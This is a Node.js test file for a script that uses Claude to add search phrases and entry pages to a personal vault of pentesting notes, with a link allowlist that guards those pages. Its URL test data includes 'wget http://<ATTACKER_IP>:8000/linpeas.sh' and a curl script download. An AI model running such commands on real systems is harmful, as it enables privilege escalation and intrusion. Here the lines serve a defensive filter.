'use strict';
// Tests for search-index.js on a throwaway vault. No network, no Claude, no server.
// Run: node --test search-index.test.js
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawnSync } = require('child_process');
const s = require('./search-index.js');

const MAP = '00 Start Here/Vault Map.md';
const body = 'This page explains the tool in enough words to be worth indexing. '.repeat(4);

function vault(extra = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'search-'));
  const files = {
    [MAP]: '# Vault Map\n\n## Notes so far\n- [[hashid]]\n',
    '01 Cyber/All-Tools/hashid.md': `---\ntitle: hashid\ntags: [tool]\n---\n\n# hashid\n${body}\n`,
    '01 Cyber/Concepts/Cryptography basics.md': `# Cryptography basics\n${body}\n`,
    ...extra,
  };
  for (const [rel, text] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), text);
  }
  return dir;
}
const read = (dir, rel) => fs.readFileSync(path.join(dir, rel), 'utf8');
const exists = (dir, rel) => fs.existsSync(path.join(dir, rel));

const entry = (p) => ({ path: p, aliases: ['hash identifier ' + path.basename(p, '.md').length],
  find: ['what kind of hash is this', 'identify a hash type', 'hash starts with $2y$'] });
const pagesIn = (input) => [...input.matchAll(/^=== PAGE: (.+) ===$/gm)].map((m) => m[1]);
const hubIn = (input) => /^=== HUB: (.+) ===$/m.exec(input)?.[1];
const hubBody = 'Start with [[hashid]] to name the type, then read [[Cryptography basics]]. '.repeat(4);

function goodClaude(calls) {
  return (instructions, input) => {
    calls.push({ instructions, input });
    const hub = hubIn(input);
    if (hub) return { code: 0, out: JSON.stringify({ title: hub, find: ['i have a hash', 'what do i do with a hash', 'crack a password hash'], body: hubBody }) };
    return { code: 0, out: 'Here:\n```json\n' + JSON.stringify({ pages: pagesIn(input).map(entry) }) + '\n```' };
  };
}

function options(dir, over = {}) {
  const log = { calls: [], alerts: [], writes: [], order: [] };
  const o = {
    vault: dir, today: '2026-12-02', dry: false, sample: false,
    prompts: { pages: 'PAGES PROMPT', hub: 'HUB PROMPT' },
    claude: goodClaude(log.calls),
    write: (rel, text) => { log.writes.push(rel); log.order.push('write'); fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true }); fs.writeFileSync(path.join(dir, rel), text); },
    snapshot: () => { log.order.push('snapshot'); return true; },
    syncOk: () => true,
    alert: (title, message) => log.alerts.push(`${title}: ${message}`),
    ...over,
  };
  return { o, log };
}

test('adds aliases and a last section without touching any existing line', () => {
  const before = '---\ntitle: x\n---\n\n# X\ntext\n';
  const after = s.addIndex(before, ['other name'], ['one two three', 'four five six', 'seven eight']);
  assert.equal(after, '---\ntitle: x\naliases:\n  - "other name"\n---\n\n# X\ntext\n\n## Find this when\n- one two three\n- four five six\n- seven eight\n');
});

test('adds frontmatter when a page has none', () => {
  const after = s.addIndex('# X\ntext', ['y name'], ['aaaaaaa']);
  assert.equal(after, '---\naliases:\n  - "y name"\n---\n\n# X\ntext\n\n## Find this when\n- aaaaaaa\n');
});

test('leaves existing aliases alone and keeps Windows line endings', () => {
  const after = s.addIndex('---\r\naliases: [a]\r\n---\r\n# X\r\n', ['new'], ['aaaaaaa']);
  assert.equal(after, '---\r\naliases: [a]\r\n---\r\n# X\r\n\r\n## Find this when\r\n- aaaaaaa\r\n');
});

test('picks only cyber pages that still need the section', () => {
  const dir = vault({
    'Life/Money/a.md': `# a\n${body}`,
    '01 Cyber/Cyber Notes/Binary.md': `# b\n${body}`,
    '01 Cyber/creating note taking system.md': `# c\n${body}`,
    '01 Cyber/I have/I have a hash.md': `# d\n${body}`,
    '01 Cyber/All-Tools/done.md': `# e\n${body}\n\n## Find this when\n- x\n`,
    '01 Cyber/All-Tools/tiny.md': '---\ntitle: tiny\n---\n# tiny\n',
    '01 Cyber/All-Tools/open.md': `# open\n${body}\n\`\`\`bash\nls\n`,
  });
  const found = s.targets(dir);
  assert.deepEqual(found.todo, ['01 Cyber/All-Tools/hashid.md', '01 Cyber/Concepts/Cryptography basics.md']);
  assert.deepEqual(found.short, ['01 Cyber/All-Tools/tiny.md']);
  assert.deepEqual(found.broken, ['01 Cyber/All-Tools/open.md']);
});

test('groups pages by count and size', () => {
  const sized = (n, size) => Array.from({ length: n }, (_, i) => ({ path: `p${i}`, size }));
  assert.deepEqual(s.batches(sized(8, 10)).map((b) => b.length), [6, 2]);
  assert.deepEqual(s.batches(sized(3, 25000)).map((b) => b.length), [1, 1, 1]);
});

test('reads JSON inside prose and gives up on prose alone', () => {
  assert.deepEqual(s.readAnswer('ok\n```json\n{"a":1}\n```\ndone'), { a: 1 });
  assert.equal(s.readAnswer('I could not do that.'), null);
});

test('drops bad aliases and bad lines', () => {
  const names = new Set(['hashid', 'hashcat', 'x']);
  const got = s.checkEntry({ aliases: ['good name', 'bad: name', 'Hashcat', 'x', 'good name'],
    find: ['- identify a hash type', 'see http://evil.test now', 'read [[Nowhere]] first', 'two\nlines here', 'tiny', 'compare a hash with [[hashid]]', 'hash starts with $2y$'] }, 'x', names);
  assert.deepEqual(got.aliases, ['good name']);
  assert.deepEqual(got.find, ['identify a hash type', 'compare a hash with [[hashid]]', 'hash starts with $2y$']);
});

test('refuses a page with fewer than three good lines and keeps at most eight', () => {
  assert.equal(s.checkEntry({ find: ['only one line here'] }, 'x', new Set()), null);
  const many = Array.from({ length: 12 }, (_, i) => `search phrase number ${i}`);
  assert.equal(s.checkEntry({ find: many }, 'x', new Set()).find.length, 8);
});

test('refuses an entry page with a broken or outside link', () => {
  const names = new Set(['hashid', 'cryptography basics']);
  const find = ['i have a hash', 'what is this hash', 'crack a password hash'];
  const ok = { title: 'I have a hash', find, body: hubBody };
  assert.equal(s.checkHub(ok, 'I have a hash', names), '');
  assert.match(s.checkHub({ ...ok, body: hubBody + '[[Nope]]' }, 'I have a hash', names), /Nope/);
  assert.match(s.checkHub({ ...ok, body: hubBody + 'http://a.evil.net' }, 'I have a hash', names), /not in your wiki/);
  assert.match(s.checkHub({ ...ok, title: 'Other' }, 'I have a hash', names), /title/);
});

// Made-up lab addresses, put together here because the GitHub build refuses private addresses written out.
const lab = (...parts) => `http://${parts.join('.')}`;

test('an entry page may use lab addresses and ones already in the wiki, and no others', () => {
  const names = new Set(['hashid', 'cryptography basics']);
  const find = ['i have a shell', 'what do i do with a shell', 'upgrade my shell'];
  const source = 'curl -L https://github.com/a/b/releases/latest/download/x.sh -o x.sh';
  const check = (extra) => s.checkHub({ title: 'I have a shell', find, body: hubBody + extra }, 'I have a shell', names, source);
  for (const ok of ['`nikto -h http://TARGET`', 'gobuster -u http://TARGET/FUZZ', 'wget http://<ATTACKER_IP>:8000/linpeas.sh',
    'http://KALI_IP:8000/file.exe', 'https://127.0.0.1:9392', `${lab(10, 10, 10, 5)}/x`, `(${lab(192, 168, 56, 105)})`,
    lab(172, 16, 0, 4), 'http://box.htb/login.', 'https://github.com/a/b/releases/latest/download/x.sh.']) {
    assert.equal(check(ok), '', ok);
  }
  for (const bad of ['http://a.evil.net/x', 'https://github.com/other/tool', 'https://github.com/a/b', 'http://TARGET@8.8.4.4',
    'http://<ip>.evil.com', 'http://8.8.8.8', 'http://172.32.0.1', '[x](HTTPS://Evil.com)']) {
    assert.match(check(bad), /not in your wiki: http/i, bad);
  }
});

test('an address from a page that was sent is allowed in the entry page built from it', () => {
  const url = 'https://github.com/x/y/releases/latest/download/tool.sh';
  const dir = vault({ '01 Cyber/All-Tools/tool.md': `# tool\nget a shell: curl -L ${url}\n${body}` });
  const good = goodClaude([]);
  const { o } = options(dir, { claude: (i, input) => {
    const hub = hubIn(input);
    if (hub !== 'I have a shell') return good(i, input);
    return { code: 0, out: JSON.stringify({ title: hub, find: ['i have a shell', 'what now with a shell', 'upgrade my shell'], body: `${hubBody}curl -L ${url}` }) };
  } });
  assert.equal(s.run(o), 0);
  assert.ok(read(dir, '01 Cyber/I have/I have a shell.md').includes(url));
});

test('a rejected entry page is shown in the report with the reason', () => {
  const dir = vault();
  const good = goodClaude([]);
  const { o } = options(dir, { dry: true, claude: (i, input) => {
    const hub = hubIn(input);
    if (hub !== 'I have a shell') return good(i, input);
    return { code: 0, out: JSON.stringify({ title: hub, find: ['a', 'b', 'c'], body: `${hubBody}see http://bad.evil.net/page for more` }) };
  } });
  assert.equal(s.run(o), 1);
  const report = read(dir, 'Life/Reports/2026-12-02 Search Index (dry run).md');
  assert.match(report, /I have a shell\.md`: .*not in your wiki: http:\/\/bad\.evil\.net\/page/);
  assert.match(report, /## Rejected entry pages[\s\S]*### I have a shell[\s\S]*see http:\/\/bad\.evil\.net\/page for more/);
  assert.ok(!exists(dir, '01 Cyber/I have/I have a shell.md'));
});

test('adds entry pages to the Vault Map once', () => {
  const once = s.addToMap('# Map\n- [[a]]\n', ['I have a hash']);
  assert.equal(once, '# Map\n- [[a]]\n\n## Search entry pages\n- [[I have a hash]]\n');
  assert.equal(s.addToMap(once, ['I have a hash']), once);
  assert.match(s.addToMap(once, ['I have a shell']), /## Search entry pages\n- \[\[I have a shell\]\]\n- \[\[I have a hash\]\]/);
});

test('a dry run writes only its report and takes no snapshot', () => {
  const dir = vault();
  const before = read(dir, '01 Cyber/All-Tools/hashid.md');
  const { o, log } = options(dir, { dry: true });
  assert.equal(s.run(o), 0);
  assert.deepEqual(log.writes, ['Life/Reports/2026-12-02 Search Index (dry run).md']);
  assert.ok(!log.order.includes('snapshot'));
  assert.equal(read(dir, '01 Cyber/All-Tools/hashid.md'), before);
  const report = read(dir, log.writes[0]);
  assert.match(report, /what kind of hash is this/);
  assert.match(report, /I have a hash/);
  assert.match(log.alerts.join(), /dry run ready/);
});

test('a real run snapshots first, then writes pages, entry pages and the map', () => {
  const dir = vault();
  const { o, log } = options(dir);
  assert.equal(s.run(o), 0);
  assert.equal(log.order[0], 'snapshot');
  assert.equal(log.order.filter((x) => x === 'snapshot').length, 1);
  assert.match(read(dir, '01 Cyber/All-Tools/hashid.md'), /## Find this when\n- what kind of hash is this/);
  for (const title of ['I have a hash', 'I have an open port', 'I found a login page', 'I have a shell']) {
    assert.match(read(dir, `01 Cyber/I have/${title}.md`), new RegExp(`# ${title}\\n`));
    assert.ok(read(dir, MAP).includes(`[[${title}]]`));
  }
  assert.match(log.alerts.join(), /Search index done/);
});

test('a second run changes nothing', () => {
  const dir = vault();
  s.run(options(dir).o);
  const { o, log } = options(dir);
  assert.equal(s.run(o), 0);
  assert.equal(log.calls.length, 0);
  assert.deepEqual(log.writes.filter((w) => !w.startsWith('Life/Reports/')), []);
});

test('a safety stop skips only that group and is reported, not retried', () => {
  const pages = Object.fromEntries(Array.from({ length: 7 }, (_, i) => [`01 Cyber/A/p${i}.md`, `# p${i}\n${body}`]));
  const dir = vault(pages);
  const calls = [];
  const good = goodClaude(calls);
  let n = 0;
  const { o, log } = options(dir, { claude: (i, input) => (n++ === 0
    ? { code: 1, out: 'Stopped by a safety classifier.' } : good(i, input)) });
  assert.equal(s.run(o), 1);
  assert.doesNotMatch(read(dir, '01 Cyber/A/p0.md'), /Find this when/);
  assert.match(read(dir, '01 Cyber/A/p6.md'), /Find this when/);
  assert.match(read(dir, 'Life/Reports/2026-12-02 Search Index.md'), /p0\.md.*safety/);
  assert.equal(calls.filter((c) => c.input.includes('p0.md ===')).length, 0);
  assert.match(log.alerts.join(), /needs you/);
});

test('a usage limit stops all further calls', () => {
  const dir = vault();
  let n = 0;
  const { o } = options(dir, { claude: () => { n++; return { code: 1, out: 'You have hit your usage limit.' }; } });
  assert.equal(s.run(o), 1);
  assert.equal(n, 1);
});

test('a page edited while Claude worked is not overwritten', () => {
  const dir = vault();
  const rel = '01 Cyber/All-Tools/hashid.md';
  const good = goodClaude([]);
  const { o } = options(dir, { claude: (i, input) => {
    if (!hubIn(input)) fs.appendFileSync(path.join(dir, rel), 'typed on the phone\n');
    return good(i, input);
  } });
  assert.equal(s.run(o), 1);
  assert.doesNotMatch(read(dir, rel), /Find this when/);
  assert.match(read(dir, 'Life/Reports/2026-12-02 Search Index.md'), /changed while/);
});

test('nothing changes when sync is not running or the snapshot fails', () => {
  for (const over of [{ syncOk: () => false }, { snapshot: () => false }]) {
    const dir = vault();
    const { o, log } = options(dir, over);
    assert.equal(s.run(o), 1);
    assert.deepEqual(log.writes, []);
    assert.match(log.alerts.join(), /needs you/);
  }
});

test('answers about pages that were not asked for are ignored', () => {
  const dir = vault({ 'Life/secret.md': '# s\n' });
  const { o } = options(dir, { claude: (i, input) => (hubIn(input) ? { code: 1, out: 'no' }
    : { code: 0, out: JSON.stringify({ pages: [entry('Life/secret.md'), entry('../x.md')] }) }) });
  s.run(o);
  assert.equal(read(dir, 'Life/secret.md'), '# s\n');
  assert.ok(!exists(dir, '01 Cyber/I have/I have a hash.md'));
});

test('the sample run asks about the sample pages only, and previews every entry page', () => {
  const dir = vault({ '01 Cyber/All-Tools/other.md': `# o\n${body}` });
  const { o, log } = options(dir, { dry: true, sample: true });
  s.run(o);
  const asked = log.calls.flatMap((c) => pagesIn(c.input).filter(() => !hubIn(c.input)));
  assert.deepEqual(asked, ['01 Cyber/Concepts/Cryptography basics.md']);
  assert.deepEqual(log.calls.map((c) => hubIn(c.input)).filter(Boolean),
    ['I have a hash', 'I have an open port', 'I found a login page', 'I have a shell']);
});

const inputFor = (log, title) => log.calls.find((c) => hubIn(c.input) === title).input;

test('an entry page is built from the most relevant pages first, whatever their names', () => {
  const filler = Object.fromEntries(Array.from({ length: 20 }, (_, i) =>
    [`01 Cyber/A/f${String(i).padStart(2, '0')}.md`, `# f\nshell\n${'x '.repeat(4500)}`]));
  const dir = vault({
    ...filler,
    '01 Cyber/Y/dense.md': `# dense\n${'a shell '.repeat(300)}`,
    '01 Cyber/Z/revshells.md': `# revshells\n${'words '.repeat(800)}`,
  });
  const { o, log } = options(dir);
  s.run(o);
  const sent = pagesIn(inputFor(log, 'I have a shell'));
  assert.deepEqual(sent.slice(0, 2), ['01 Cyber/Z/revshells.md', '01 Cyber/Y/dense.md']);
  assert.ok(sent.length < 22, 'the size limit still applies');
});

test('an empty page is marked in the list and its text is not sent', () => {
  const rel = '01 Cyber/Password attacks/JhonTheReaper.md';
  const dir = vault({ [rel]: '# JhonTheReaper\n' });
  const { o, log } = options(dir);
  s.run(o);
  const input = inputFor(log, 'I found a login page');
  assert.match(input, /^- \[\[JhonTheReaper\]\]: EMPTY page/m);
  assert.ok(!pagesIn(input).includes(rel));
});

test('the word authorized alone does not make a page about logins', () => {
  const dir = vault({
    '01 Cyber/A/scan.md': `# scan\nOnly on systems you are authorized to test. ${body}`,
    '01 Cyber/A/basic.md': `# basic\nHTTP authentication asks for a name. ${body}`,
  });
  const { o, log } = options(dir);
  s.run(o);
  const sent = pagesIn(inputFor(log, 'I found a login page'));
  assert.ok(sent.includes('01 Cyber/A/basic.md'));
  assert.ok(!sent.includes('01 Cyber/A/scan.md'));
});

test('the command line gives Claude no tools and sends the alert', () => {
  const dir = vault();
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'search-cli-'));
  const fake = path.join(tmp, 'claude.js');
  fs.writeFileSync(fake, `const fs=require('fs');fs.appendFileSync(${JSON.stringify(path.join(tmp, 'args'))},JSON.stringify(process.argv.slice(2))+'\\n');
    const input=fs.readFileSync(0,'utf8');const pages=[...input.matchAll(/^=== PAGE: (.+) ===$/gm)].map(m=>m[1]);
    console.log(JSON.stringify({pages:pages.map(p=>({path:p,find:['first phrase here','second phrase here','third phrase here']}))}));`);
  const curl = path.join(tmp, 'curl.js');
  fs.writeFileSync(curl, `require('fs').appendFileSync(${JSON.stringify(path.join(tmp, 'alerts'))},process.argv.slice(2).join(' ')+'\\n');`);
  fs.writeFileSync(path.join(tmp, 'alerts.env'), 'NTFY_URL=http://ntfy.test/topic\n');
  const done = spawnSync(process.execPath, [path.join(__dirname, 'search-index.js'), '--dry-run'], { encoding: 'utf8', env: {
    ...process.env, VAULT_DIR: dir, TODAY: '2026-12-02', ALERTS_ENV: path.join(tmp, 'alerts.env'), RUN_DIR: tmp,
    CLAUDE_CMD: JSON.stringify([process.execPath, fake]), VAULT_CMD: '[]',
    SYNC_CMD: JSON.stringify([process.execPath, '-e', '0']), ALERT_CMD: JSON.stringify([process.execPath, curl]),
  } });
  const args = JSON.parse(fs.readFileSync(path.join(tmp, 'args'), 'utf8').split('\n')[0]);
  assert.equal(args[args.indexOf('--tools') + 1], '');
  assert.ok(args.includes('--strict-mcp-config'));
  assert.ok(exists(dir, 'Life/Reports/2026-12-02 Search Index (dry run).md'), done.stdout + done.stderr);
  assert.match(fs.readFileSync(path.join(tmp, 'alerts'), 'utf8'), /ntfy\.test\/topic/);
});
